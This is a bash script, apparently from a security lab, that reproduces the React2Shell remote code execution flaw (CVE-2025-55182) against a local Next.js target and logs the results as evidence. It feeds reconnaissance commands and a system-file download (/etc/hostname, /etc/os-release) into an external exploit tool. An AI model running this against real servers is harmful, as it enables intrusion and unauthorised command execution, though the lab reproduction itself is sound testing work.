#!/usr/bin/env bash
# Uji reproduksi React2Shell (CVE-2025-55182) terhadap target laboratorium.
# Usage: ./test-react2shell.sh [target_url] [output_file]
set -uo pipefail
TARGET="${1:-http://127.0.0.1:3005/}"
OUT="${2:-evidence/react2shell-hasil-uji.txt}"
mkdir -p "$(dirname "$OUT")" evidence/downloaded

# Tunggu Next.js dev server siap sebelum mengirim payload RSC
for i in $(seq 1 120); do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$TARGET" 2>/dev/null || echo 000)
  if [ "$code" = "200" ]; then
    sleep 2   # beri waktu Server Action ter-registrasi
    echo "[*] Target siap setelah ${i}s" >&2
    break
  fi
  [ "$i" -eq 120 ] && { echo "[!] Target tidak siap setelah 120 detik" >&2; exit 1; }
  sleep 1
done

{
  echo "==================================================================="
  echo " HASIL UJI React2Shell / CVE-2025-55182 - $(date -u +%Y-%m-%dT%H:%M:%SZ)"
  echo " Target: $TARGET"
  echo " Tool  : https://github.com/xalgord/React2Shell"
  echo "==================================================================="
  printf '%s\n' \
    'id' \
    'whoami' \
    'pwd' \
    'uname -a' \
    'cat /etc/os-release | head -3' \
    'ls -la /app | head -12' \
    '.download /etc/hostname evidence/downloaded/hostname.txt' \
    '.exit' \
    | timeout 180 python3 tools/react2shell.py -u "$TARGET" 2>&1
  echo
  echo "==================================================================="
  echo " File hasil download (.download):"
  cat evidence/downloaded/hostname.txt 2>/dev/null || echo "(tidak ada)"
  echo
  echo " Catatan: container berjalan sebagai root, jadi '.root' (sudo -i)"
  echo "          tidak diperlukan untuk menunjukkan eskalasi di lab ini."
  echo "==================================================================="
} 2>&1 | sed 's/\x1b\[[0-9;]*m//g' | tee "$OUT"
